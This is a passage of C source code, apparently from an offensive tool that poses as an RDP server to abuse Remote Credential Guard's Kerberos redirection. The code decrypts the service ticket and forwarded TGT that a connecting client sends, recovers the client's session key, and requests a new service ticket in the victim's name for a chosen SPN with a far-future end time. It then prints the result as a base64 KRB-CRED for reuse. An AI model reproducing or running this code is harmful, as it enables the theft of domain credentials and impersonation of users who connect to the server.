			memcpy(&ticket_info.value.flags, &enc_tgs_reply->flags, sizeof(KERB_TICKET_FLAGS));

			ticket_info.value.bit_mask |= KERB_CRED_INFO_starttime_present;
			memcpy(&ticket_info.value.starttime, &enc_tgs_reply->starttime, sizeof(KERB_TIME));

			ticket_info.value.bit_mask |= endtime_present;
			memcpy(&ticket_info.value.endtime, &enc_tgs_reply->endtime, sizeof(KERB_TIME));

			ticket_info.value.bit_mask |= KERB_CRED_INFO_renew_until_present;
			memcpy(&ticket_info.value.renew_until, &enc_tgs_reply->renew_until, sizeof(KERB_TIME));

			ticket_info.value.bit_mask |= service_realm_present;
			memcpy(&ticket_info.value.service_realm, &enc_tgs_reply->server_realm, sizeof(KERB_REALM));

			ticket_info.value.bit_mask |= service_name_present;
			memcpy(&ticket_info.value.service_name, &enc_tgs_reply->server_name, sizeof(KERB_PRINCIPAL_NAME));

			KERB_ENCRYPTED_CRED enc_cred;
			memset(&enc_cred, 0, sizeof(enc_cred));

			enc_cred.ticket_info = &ticket_info;

			ULONG cbEncCred = 0;
			PVOID pvEncCred = NULL;

			if (asn1_encode_kerb(&enc_cred, KERB_ENCRYPTED_CRED_PDU, &pvEncCred, &cbEncCred))
			{
				KERB_CRED_tickets_Element tickets;
				memset(&tickets, 0, sizeof(tickets));

				tickets.next = NULL;
				memcpy(&tickets.value, &tgs_reply->ticket, sizeof(KERB_TICKET));

				KERB_CRED cred;
				memset(&cred, 0, sizeof(cred));

				cred.version = 5;
				cred.message_type = kerb_mt_KrbCred;
				cred.tickets = &tickets;
				cred.encrypted_part.cipher_text.value = pvEncCred;
				cred.encrypted_part.cipher_text.length = cbEncCred;

				ULONG cbCred = 0;
				PVOID pvCred = NULL;

				if (asn1_encode_kerb(&cred, KERB_CRED_PDU, &pvCred, &cbCred))
				{
					base64_print(pvCred, cbCred);

					result = TRUE;

					free(pvCred);
				}

				free(pvEncCred);
			}

			asn1_free_kerb(enc_tgs_reply, KERB_ENCRYPTED_TGS_REPLY_PDU);
		}

		asn1_free_kerb(tgs_reply, KERB_TGS_REPLY_PDU);
	}

	return result;
}

BOOL tsssp_rdpear_send_kerb_request_tgs(TSSSP_SERVER_CONTEXT* server_context, TSSSP_CLIENT_CONTEXT* client_context, LPCSTR domain, LPCSTR spn, KERB_TICKET* tgt, KERBISO_REMOTE_ENCRYPTION_KEY* key)
{
	BOOL result = FALSE;

	char sname_buffer[256];
	memset(sname_buffer, 0, sizeof(sname_buffer));
	strcpy_s(sname_buffer, sizeof(sname_buffer), spn);

	LPSTR sname_separator = strchr(sname_buffer, '/');

	if (sname_separator != NULL)
	{
		*sname_separator = '\0';

		BYTE kdc_options[4];
		memset(kdc_options, 0, sizeof(kdc_options));

		kerb_set_bitstring32(kdc_options, kerb_kdc_opt_Forwardable | kerb_kdc_opt_Renewable | kerb_kdc_opt_Canonicalize);

		KERB_PRINCIPAL_NAME_name_string_Element server_names[2];
		memset(server_names, 0, sizeof(server_names));

		server_names[0].value = sname_buffer;
		server_names[0].next = &server_names[1];
		server_names[1].value = sname_separator + 1;
		server_names[1].next = NULL;

		KERB_KDC_REQUEST_BODY_encryption_type_Element encryption_types[3];
		encryption_types[0].value = kerb_etype_aes256;
		encryption_types[0].next = &encryption_types[1];
		encryption_types[1].value = kerb_etype_aes128;
		encryption_types[1].next = &encryption_types[2];
		encryption_types[2].value = kerb_etype_rc4_hmac;
		encryption_types[2].next = NULL;

		KERB_TGS_REQUEST tgs_request;
		memset(&tgs_request, 0, sizeof(tgs_request));

		tgs_request.version = 5;
		tgs_request.message_type = kerb_mt_KrbTgsReq;

		tgs_request.request_body.kdc_options.value = kdc_options;
		tgs_request.request_body.kdc_options.length = sizeof(kdc_options) * 8;

		tgs_request.request_body.realm = (KERB_REALM)domain;

		tgs_request.request_body.bit_mask |= KERB_KDC_REQUEST_BODY_server_name_present;
		tgs_request.request_body.server_name.name_type = kerb_NT_SRV_INST;
		tgs_request.request_body.server_name.name_string = server_names;

		tgs_request.request_body.endtime.year = 2100;
		tgs_request.request_body.endtime.month = 9;
		tgs_request.request_body.endtime.day = 13;
		tgs_request.request_body.endtime.hour = 2;
		tgs_request.request_body.endtime.minute = 48;
		tgs_request.request_body.endtime.second = 5;
		tgs_request.request_body.endtime.millisecond = 0;
		tgs_request.request_body.endtime.universal = 1;
		tgs_request.request_body.endtime.diff = 0;

		tgs_request.request_body.nonce = rand();
		tgs_request.request_body.encryption_type = encryption_types;

		ULONG cbTgsChecksum = 0;
		PVOID pvTgsChecksum = NULL;

		if (tsssp_rdpear_send_kerb_request_compute_tgs_checksum(server_context, client_context, key, &tgs_request.request_body, &pvTgsChecksum, &cbTgsChecksum))
		{
			ULONG cbApReqAuthenticator = 0;
			PVOID pvApReqAuthenticator = NULL;

			if (tsssp_rdpear_send_kerb_request_create_ap_req_authenticator(server_context, client_context, key, pvTgsChecksum, cbTgsChecksum, &pvApReqAuthenticator, &cbApReqAuthenticator))
			{
				KERB_ENCRYPTED_DATA* ap_req_authenticator = NULL;

				if (asn1_decode_kerb(pvApReqAuthenticator, cbApReqAuthenticator, KERB_ENCRYPTED_DATA_PDU, &ap_req_authenticator))
				{
					BYTE ap_options[4];
					memset(ap_options, 0, sizeof(ap_options));

					KERB_AP_REQUEST ap_request;
					memset(&ap_request, 0, sizeof(ap_request));

					ap_request.version = 5;
					ap_request.message_type = kerb_mt_KrbApReq;

					ap_request.ap_options.value = ap_options;
					ap_request.ap_options.length = sizeof(ap_options) * 8;

					memcpy(&ap_request.ticket, tgt, sizeof(KERB_TICKET));
					memcpy(&ap_request.authenticator, ap_req_authenticator, sizeof(KERB_ENCRYPTED_DATA));

					ULONG cbApRequest = 0;
					PVOID pvApRequest = NULL;

					if (asn1_encode_kerb(&ap_request, KERB_AP_REQUEST_PDU, &pvApRequest, &cbApRequest))
					{
						BYTE pac_options[4];
						memset(pac_options, 0, sizeof(pac_options));

						kerb_set_bitstring32(pac_options, kerb_pac_opt_BranchAware);

						KERB_PA_PAC_OPTIONS pa_pac_options;
						memset(&pa_pac_options, 0, sizeof(pa_pac_options));

						pa_pac_options.pac_flags.value = pac_options;
						pa_pac_options.pac_flags.length = sizeof(pac_options) * 8;

						ULONG cbPaPacOptions = 0;
						PVOID pvPaPacOptions = NULL;

						if (asn1_encode_kerb(&pa_pac_options, KERB_PA_PAC_OPTIONS_PDU, &pvPaPacOptions, &cbPaPacOptions))
						{
							KERB_KDC_REQUEST_preauth_data_Element pa_data[2];
							pa_data[0].value.preauth_data_type = kerb_PA_TGS_REQ;
							pa_data[0].value.preauth_data.value = pvApRequest;
							pa_data[0].value.preauth_data.length = cbApRequest;
							pa_data[0].next = &pa_data[1];
							pa_data[1].value.preauth_data_type = kerb_PA_PAC_OPTIONS;
							pa_data[1].value.preauth_data.value = pvPaPacOptions;
							pa_data[1].value.preauth_data.length = cbPaPacOptions;
							pa_data[1].next = NULL;

							tgs_request.bit_mask |= KERB_KDC_REQUEST_preauth_data_present;
							tgs_request.preauth_data = pa_data;

							ULONG cbTgsRequest = 0;
							PVOID pvTgsRequest = NULL;

							if (asn1_encode_kerb(&tgs_request, KERB_TGS_REQUEST_PDU, &pvTgsRequest, &cbTgsRequest))
							{
								ULONG cbTgsReply = 0;
								PVOID pvTgsReply = NULL;

								if (kerb_send_kdc_request(domain, pvTgsRequest, cbTgsRequest, &pvTgsReply, &cbTgsReply))
								{
									ULONG cbEncTgsReply = 0;
									PVOID pvEncTgsReply = NULL;

									if (tsssp_rdpear_send_kerb_request_unpack_kdc_reply_body(server_context, client_context, key, pvTgsReply, cbTgsReply, &pvEncTgsReply, &cbEncTgsReply))
									{
										if (tsssp_rdpear_send_kerb_request_reformat(pvTgsReply, cbTgsReply, pvEncTgsReply, cbEncTgsReply))
											result = TRUE;

										free(pvEncTgsReply);
									}

									free(pvTgsReply);
								}

								free(pvTgsRequest);
							}

							free(pvPaPacOptions);
						}

						free(pvApRequest);
					}

					asn1_free_kerb(ap_req_authenticator, KERB_ENCRYPTED_DATA_PDU);
				}

				free(pvApReqAuthenticator);
			}

			free(pvTgsChecksum);
		}
	}

	return result;
}

BOOL tsssp_rdpear_send_kerb_request_service_ticket(TSSSP_SERVER_CONTEXT* server_context, TSSSP_CLIENT_CONTEXT* client_context, LPCSTR domain, LPCSTR spn)
{
	BOOL result = FALSE;

	KERB_TICKET_LOGON* primary_creds = (KERB_TICKET_LOGON*)server_context->pvPrimaryCreds;

	if (server_context->pvPrimaryCreds != NULL &&
		server_context->cbPrimaryCreds >= sizeof(KERB_TICKET_LOGON) && 
		server_context->cbPrimaryCreds >= (uintptr_t)primary_creds->ServiceTicket + primary_creds->ServiceTicketLength && 
		server_context->cbPrimaryCreds >= (uintptr_t)primary_creds->TicketGrantingTicket + primary_creds->TicketGrantingTicketLength)
	{
		KERB_TICKET* service_ticket = NULL;

		if (asn1_decode_kerb((BYTE*)primary_creds + (uintptr_t)primary_creds->ServiceTicket, primary_creds->ServiceTicketLength, KERB_TICKET_PDU, &service_ticket))
		{
			ULONG cbLongTermKey = 0;
			PVOID pvLongTermKey = NULL;

			switch (service_ticket->encrypted_part.encryption_type)
			{
			case kerb_etype_rc4_hmac:
				cbLongTermKey = 16;
				pvLongTermKey = server_context->spnego.kerb.longterm_key_rc4;
				break;
			case kerb_etype_aes128:
				cbLongTermKey = 16;
				pvLongTermKey = server_context->spnego.kerb.longterm_key_aes128;
				break;
			case kerb_etype_aes256:
				cbLongTermKey = 32;
				pvLongTermKey = server_context->spnego.kerb.longterm_key_aes256;
				break;
			default:
				printf("Kerberos redirected service ticket was encrypted with unsupported etype: %d\n", service_ticket->encrypted_part.encryption_type);
				break;
			}

			if (pvLongTermKey != NULL && cbLongTermKey != 0)
			{
				ULONG cbEncTicket = 0;
				PVOID pvEncTicket = NULL;

				if (kerb_decrypt(service_ticket->encrypted_part.encryption_type, kerb_ku_AsRepTgsRep, pvLongTermKey, cbLongTermKey,
					service_ticket->encrypted_part.cipher_text.value, service_ticket->encrypted_part.cipher_text.length, &pvEncTicket, &cbEncTicket))
				{
					KERB_ENCRYPTED_TICKET* enc_ticket = NULL;

					if (asn1_decode_kerb(pvEncTicket, cbEncTicket, KERB_ENCRYPTED_TICKET_PDU, &enc_ticket))
					{
						KERB_CRED* kerb_cred = NULL;

						if (asn1_decode_kerb((BYTE*)primary_creds + (uintptr_t)primary_creds->TicketGrantingTicket, primary_creds->TicketGrantingTicketLength, KERB_CRED_PDU, &kerb_cred))
						{
							ULONG cbEncCred = 0;
							PVOID pvEncCred = NULL;

							if (kerb_decrypt(kerb_cred->encrypted_part.encryption_type, kerb_ku_KrbCredEncryptedPart, enc_ticket->key.keyvalue.value, enc_ticket->key.keyvalue.length,
								kerb_cred->encrypted_part.cipher_text.value, kerb_cred->encrypted_part.cipher_text.length, &pvEncCred, &cbEncCred))
							{
								KERB_ENCRYPTED_CRED* enc_cred = NULL;

								if (asn1_decode_kerb(pvEncCred, cbEncCred, KERB_ENCRYPTED_CRED_PDU, &enc_cred))
								{
									KERBISO_REMOTE_ENCRYPTION_KEY encryption_key;
									memset(&encryption_key, 0, sizeof(encryption_key));

									encryption_key.KeyType = enc_cred->ticket_info->value.key.keytype;
									encryption_key.KeyValue.Value = enc_cred->ticket_info->value.key.keyvalue.value;
									encryption_key.KeyValue.Length = enc_cred->ticket_info->value.key.keyvalue.length;

									result = tsssp_rdpear_send_kerb_request_tgs(server_context, client_context, domain, spn, &kerb_cred->tickets->value, &encryption_key);

									asn1_free_kerb(enc_cred, KERB_ENCRYPTED_CRED_PDU);
								}

								free(pvEncCred);
							}

							asn1_free_kerb(kerb_cred, KERB_CRED_PDU);
						}

						asn1_free_kerb(enc_ticket, KERB_ENCRYPTED_TICKET_PDU);
					}

					free(pvEncTicket);
				}
			}

			asn1_free_kerb(service_ticket, KERB_TICKET_PDU);
		}
	}

	return result;
}
#endif /* !RCG_NTLM_ONLY */
